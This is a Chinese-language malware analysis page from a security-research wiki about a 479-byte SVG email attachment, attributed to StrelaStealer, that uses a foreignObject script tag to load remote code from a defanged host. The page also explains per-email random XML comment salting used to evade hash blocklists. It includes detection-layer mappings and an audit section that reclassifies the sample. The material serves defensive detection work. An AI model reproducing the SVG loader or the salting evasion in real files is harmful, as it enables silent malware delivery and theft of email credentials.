---
type: sample-analysis
title: "Web 2025-07 StrelaStealer 极简 479 字节随机 XML 注释加盐 SVG 走私（CDHF205 03(IN) Rg LT.svg 外链加载 zebloexpress[.]com/?u=script 实样）"
track: 其他用户行为诱骗
platform: Web
family: "StrelaStealer-Salted-SVG"
sha256: c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0
sample_date: "2025-07-17"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/c10f0da2547c3d5c/c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.svg"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["SVG foreignObject XHTML execution", "external script loader"]
coercion_mechanisms: ["benign vector-image attachment disguise"]
evasion_techniques: ["random XML comment hash salting", "foreignObject script execution", "decoupled remote payload fetch"]
solvable_layers: ["SG", "HSDR", "page-tagger", "3B-Agent"]
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: silent_infostealer_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# Web 2025-07 StrelaStealer 极简 479 字节随机 XML 注释加盐 SVG 走私（CDHF205 03(IN) Rg LT.svg 外链加载 zebloexpress[.]com/?u=script 实样）

> 归属主线：`密码框诱导` | 平台：`Web` | 家族：`StrelaStealer-Salted-SVG` | 关联事件页：[[[事件] StrelaStealer 欧洲本地化假发票ZIP与WebDAV无文件邮箱凭据窃密木马]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0` |
| **归档 SHA-256（MalwareBazaar）** | `c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0` |
| **原始样本名 / 格式 / 体积** | `CDHF205 03(IN) Rg LT.svg` / `svg` / `479` bytes |
| **捕获时间 / 家族标签** | `2025-07-17` / `StrelaStealer` |
| **本地解压样本路径（永久留存）** | [c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.svg](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/c10f0da2547c3d5c/c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.svg) |
| **本地原始加密归档（永久留存）** | [c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.zip) |

## 2. 核心逆向发现与攻击手法剖析

2025-07-17 捕获的 **`StrelaStealer` 极简 479 字节哈希变异 `.svg` 附件 `CDHF205 03(IN) Rg LT.svg`**。与第 50 波 15.5 KB 完整排版 SVG（`25f589f3`）相比，该变体剥离了所有本地 CSS 与界面文案，仅保留 `<foreignObject>` + `<script src="hxxps://zebloexpress[.]com/?u=script">`，并在首尾插入每封邮件独立随机生成的 XML 注释盐（`<!-- utex4rg6pbe0jsxhq5n8klf4 -->` 与 `<!-- z1b64q50zycako -->`）实现“一邮一哈希”，所有钓鱼界面与窃密载荷完全在远端动态渲染下发！

### 实测字节级取证证据
- 完整 479 字节加盐 SVG 实证：`<!-- utex4rg6pbe0jsxhq5n8klf4 --><foreignObject ...><script src='hxxps://zebloexpress[.]com/?u=script'></script>...</foreignObject><!-- z1b64q50zycako -->`。

## 3. 端到端诱骗与执行链条

一邮一盐批量群发 479 字节 `.svg` 绕过哈希黑名单 -> 浏览器打开即向 `zebloexpress[.]com/?u=script` 拉取动态脚本走私下载 `StrelaStealer` 窃取邮箱密码。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, page-tagger, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 与 `page-tagger` 忽略 SVG 注释，凡邮件/本地 `.svg` 含 `<foreignObject>` + 外链 `<script src=...>` 直接 100% 静态判黑。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, page-tagger, 3B-Agent` — 479 字节 SVG 全文可见，外链 script 以明文写入，SG 静态层可直接抽取；随机 XML 注释仅干扰哈希与签名稳定性，不阻碍字符串检测，故保留 SG。
- **落盘二进制精确校验**：`SHA-256 = c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/c10f0da2547c3d5c/c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.svg)

**实证复核摘要**：样本为 479 字节明文 SVG，哈希与磁盘实样一致；其通过 foreignObject 嵌套 XHTML 执行外链脚本 hxxps://zebloexpress[.]com/?u=script，并以两段随机 XML 注释加盐破坏哈希与签名一致性。本地文件不含窃密或假密码框代码，实际行为完全取决于未留存的远程 ?u=script 响应，应归类为静默窃密投递 loader 而非密码框诱导。StrelaStealer 家族归属与原始文件名均无字节证据。

**本地磁盘实测证据锚点**：
- 实样 479 字节，SHA-256 c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0 与磁盘一致；SVG 以 foreignObject 内嵌 XHTML，再以 script src 外链 hxxps://zebloexpress[.]com/?u=script，为文件内唯一外链。
- 文件含两段随机 XML 注释 utex4rg6pbe0jsxhq5n8klf4 与 z1b64q50zycako，无业务语义，属加盐混淆。
- 除该外链外无内联下载或窃密逻辑，has_pwd_input=false，未见任何密码输入框。

**自查纠偏记录（较旧版报告修正项）**：
- StrelaStealer 家族定名与原始文件名 CDHF205 03(IN) Rg LT.svg 均无本地字节支撑，实样只是通用 SVG 外链加载器。
- 目录归入[密码框诱导]，但实样无假密码框、无登录表单、无银行覆盖层（has_pwd_input=false），与目录口径不符，应按静默投递样本重分类。
- Email-Credential-Stealer 行为标签同样依赖家族情报，本地字节无法证实。
<!-- CLAUDE_AUDIT_END -->
